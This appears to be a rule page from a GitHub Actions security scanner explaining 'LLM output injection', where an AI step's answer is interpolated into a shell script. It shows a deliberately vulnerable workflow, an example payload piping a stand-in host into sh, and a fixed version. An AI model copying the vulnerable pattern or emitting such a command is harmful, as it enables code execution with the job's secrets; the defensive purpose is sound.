# LLM Output Injection

## Description

A model's answer is shaped by whatever it read, so output from an LLM step is as untrusted as the issue, pull request or file behind it. [^owasp_llm05] Interpolating `${{ steps.<llm>.outputs.response }}` into a `run:` script substitutes that answer into the shell source before it runs, the same way `${{ github.event.issue.title }}` would. An attacker who gets the model to answer `bug; curl https://evil.example | sh` gets that command executed. actsense reports **critical** when the workflow runs on events outsiders can trigger and **high** otherwise.

## Vulnerable Instance

- A step with an `id` calls a model (for example `actions/ai-inference` or an agent action).
- A later step interpolates that step's outputs into `run:`.

```yaml
on:
  issues:
    types: [opened]
jobs:
  label:
    runs-on: ubuntu-latest
    steps:
      - id: ai
        uses: actions/ai-inference@v1
        with:
          prompt: "Suggest one label for: ${{ github.event.issue.title }}"
      - run: gh issue edit ${{ github.event.issue.number }} --add-label ${{ steps.ai.outputs.response }}
```

## Mitigation Strategies

1. **Pass model output through `env:`** and quote it: `--add-label "$LABEL"`.
2. **Validate against an allow-list**: Accept only the labels, versions or commands you expect.
3. **Never `eval` model output** or build commands from it.

### Secure Version

```diff
-      - run: gh issue edit ${{ github.event.issue.number }} --add-label ${{ steps.ai.outputs.response }}
+      - env:
+          LABEL: ${{ steps.ai.outputs.response }}
+        run: |
+          case "$LABEL" in bug|enhancement|question) ;; *) exit 0 ;; esac
+          gh issue edit "${{ github.event.issue.number }}" --add-label "$LABEL"
```

## Impact

| Dimension | Severity | Notes |
| --- | --- | --- |
| Likelihood | ![High](https://img.shields.io/badge/-High-orange?style=flat-square) | Steering a model's short answer with injected text is easy. |
| Risk | ![High](https://img.shields.io/badge/-High-orange?style=flat-square) | Arbitrary command execution on the runner with the job's token and secrets. |
| Blast radius | ![Moderate](https://img.shields.io/badge/-Moderate-yellow?style=flat-square) | Limited to what the job can reach. |

## References

- OWASP, "LLM05: Improper Output Handling," https://genai.owasp.org/llmrisk/llm052025-improper-output-handling/ [^owasp_llm05]
- GitHub Docs, "Script injections," https://docs.github.com/en/actions/concepts/security/script-injections

---

[^owasp_llm05]: OWASP, "LLM05: Improper Output Handling," https://genai.owasp.org/llmrisk/llm052025-improper-output-handling/
